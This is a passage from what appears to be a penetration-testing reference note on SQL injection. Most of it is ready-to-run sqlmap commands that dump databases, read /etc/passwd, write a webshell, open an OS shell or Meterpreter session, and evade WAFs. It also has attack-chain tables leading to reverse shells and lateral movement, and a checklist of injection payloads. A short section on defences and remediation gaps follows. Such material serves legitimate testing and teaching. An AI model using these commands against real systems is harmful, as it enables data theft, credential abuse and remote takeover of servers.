# With cookie auth
sqlmap -u "http://target.com/page?id=1" --cookie "session=<value>" --batch

# From Burp saved request file
sqlmap -r request.txt --batch
```

### Enumeration

```bash
# Get current DB
sqlmap -u "http://target.com/page?id=1" --current-db

# List all databases
sqlmap -u "http://target.com/page?id=1" --dbs

# List tables in a DB
sqlmap -u "http://target.com/page?id=1" -D target_db --tables

# Dump a table
sqlmap -u "http://target.com/page?id=1" -D target_db -T users --dump

# Dump all
sqlmap -u "http://target.com/page?id=1" --dump-all
```

### File operations

```bash
# Read file
sqlmap -u "http://target.com/page?id=1" --file-read /etc/passwd

# Write webshell
sqlmap -u "http://target.com/page?id=1" --file-write ./shell.php --file-dest /var/www/html/shell.php
```

### OS shell / RCE

```bash
# Interactive OS shell — automates the per-DBMS path from "RCE via SQLi" above:
#   MySQL/PostgreSQL → uploads a UDF / uses COPY FROM PROGRAM   MSSQL → auto-enables xp_cmdshell
sqlmap -u "http://target.com/page?id=1" --os-shell

# Single command instead of an interactive shell
sqlmap -u "http://target.com/page?id=1" --os-cmd "whoami"

# OOB: pop a Meterpreter/VNC via Metasploit (needs msf; great when the shell is blind)
sqlmap -u "http://target.com/page?id=1" --os-pwn

# sqlmap shell (SQL-level, not OS)
sqlmap -u "http://target.com/page?id=1" --sql-shell
```

> [!note] `--os-shell` needs **DBA** and usually **stacked-query** support; add `--technique=E` or `--dbms`/`--web-root` hints if it struggles. Confirm privilege first: `--is-dba`, `--privileges`, `--current-user`. No DBA → `--os-shell` will fail; fall back to `--file-write` (webshell) or dump-and-reuse-creds.

### Tuning

```bash
# Specify injection technique
--technique=U        # Union
--technique=B        # Boolean blind
--technique=T        # Time blind
--technique=E        # Error-based
--technique=BEUSTQ   # All (B=boolean E=error U=union S=stacked T=time Q=inline)

# Specify DBMS to skip detection
--dbms=mysql

# Increase threads / level / risk
--threads=5
--level=5            # More injection points tested (default 1)
--risk=3             # More aggressive payloads (default 1, can break apps)

# WAF bypass
--tamper=space2comment
--tamper=between,randomcase,space2comment
--random-agent       # Random User-Agent
--delay=1            # Add delay between requests
--proxy=http://127.0.0.1:8080   # Route through Burp

# Skip URL encoding
--skip-urlencode
```

### Common tamper scripts

| Tamper | Effect |
|--------|--------|
| `space2comment` | Replaces spaces with `/**/` |
| `randomcase` | Randomizes keyword case |
| `between` | Replaces `>` with `BETWEEN x AND y` |
| `charencode` | URL-encodes payload |
| `charunicodeescape` | Unicode-escapes characters |
| `equaltolike` | Replaces `=` with `LIKE` |
| `base64encode` | Base64-encodes payload |

---

## Attack Chains

| Chain | Steps |
|-------|-------|
| SQLi → Cred dump → Admin panel | Dump `users` table → crack/reuse hash → login |
| SQLi → File write → Webshell | `INTO OUTFILE` → browse to shell → RCE |
| SQLi → MSSQL → xp_cmdshell → Shell | Enable + exec → reverse shell |
| SQLi → LOAD_FILE → Config files | Read `config.php` / `.env` → DB creds / secrets |
| SQLi → Cred dump → SSH/RDP | Crack hashes → lateral movement |
| SQLi → PostgreSQL → COPY FROM PROGRAM | OS command exec → reverse shell |

---

## Prevention (Know the Defenses)

What you're up against, and where each control still leaks — useful for the remediation section of a report.

| Control | Stops | Residual gap |
|---|---|---|
| **Parameterised queries / prepared statements** | All value-context injection | **Cannot parameterise identifiers** — table/column names, `ORDER BY`, `LIMIT` in some drivers. Those stay string-built |
| **Stored procedures** | Only if they parameterise internally | A proc that concatenates its arguments into dynamic SQL is just as injectable |
| **ORM / query builder** | Most common cases | Raw-query escape hatches (`.raw()`, `.whereRaw()`, `@Query`) reintroduce it |
| **Allowlist input validation** | Identifier contexts prepared statements can't cover | Only as good as the list; the right control for `ORDER BY` |
| **Least-privilege DB account** | Doesn't stop injection — caps the blast radius | Kills `FILE`/`INTO OUTFILE`, `xp_cmdshell`, `COPY FROM PROGRAM` |
| **`secure_file_priv` / disabled `xp_cmdshell`** | The RCE escalation path | Data extraction is untouched |
| **WAF** | Naive payloads | Every technique in [[#Filter Bypass / WAF Evasion]] — a detection layer, not a fix |
| **Escaping user input by hand** | Almost nothing reliably | Charset tricks, numeric context (no quotes to escape), second-order |

> [!warning]
> "We use prepared statements" is not, by itself, a valid remediation claim — always test `ORDER BY`, sort/direction parameters, and any dynamic table or column name. Those are the fields a parameterised codebase still concatenates, and they're where injection survives in otherwise-clean applications.

---

## Quick Reference Checklist

```bash
1. Identify injection points
   - All GET/POST params, cookies, headers
   - JSON body fields

2. Probe for injection
   - Single quote: '
   - Boolean: ' AND 1=1-- - vs ' AND 1=2-- -
   - Time: ' OR SLEEP(5)-- -

3. Determine injection type
   - Error visible → error-based
   - Different output → union or boolean
   - Only timing → time-based blind

4. Union-based: find column count
   - ORDER BY 1,2,3... until error
   - Find printable column (UNION SELECT 'a',NULL...)

5. Enumerate
   - @@version / user() / database()
   - information_schema.schemata → tables → columns
   - Target table dump

6. Escalate
   - Check FILE privilege + secure_file_priv
   - Write webshell if writable web root
   - MSSQL: try xp_cmdshell
   - PostgreSQL: try COPY FROM PROGRAM

7. Don't forget non-param injection points
   - HTTP headers: User-Agent, X-Forwarded-For, Referer
   - sqlmap --level=3 tests UA/Referer (5 adds Host); mark others with -H "X-Forwarded-For: *"
   - JSON body fields

8. If input is stored (registration, profile, etc.)
   - Test second-order SQLi — trigger via secondary feature
   - sqlmap --second-url for automated testing

9. If MSSQL or PostgreSQL — try stacked queries
   - MSSQL '; WAITFOR DELAY '0:0:5'-- -  ·  PostgreSQL '; SELECT pg_sleep(5)-- -  to confirm
   - Chain xp_cmdshell enable + exec in one payload

10. Automate with sqlmap
    - --batch for non-interactive
    - -r request.txt from Burp
    - --os-shell for interactive access
    - Add tamper scripts if WAF present
```

> For NoSQL injection (MongoDB, Redis, CouchDB) see [[Techniques/NoSQL Injection|NoSQL Injection]]

> [!note] **See also** — the service-side attack notes for the databases behind these injections: [[Services/Database Services/MySQL|MySQL]] (`INTO OUTFILE`, UDF RCE), [[Services/Database Services/MSSQL|MSSQL]] (`xp_cmdshell`, linked servers), [[Services/Database Services/PostgreSQL|PostgreSQL]] (`COPY … TO/FROM PROGRAM`, `lo_export` webshell) and [[Services/Database Services/SQLite|SQLite]] (dialect quirks, `ATTACH`/`writefile` webshell).

---

*Created: 2026-02-27*
*Updated: 2026-12-18*
*Model: claude-opus-5-5*
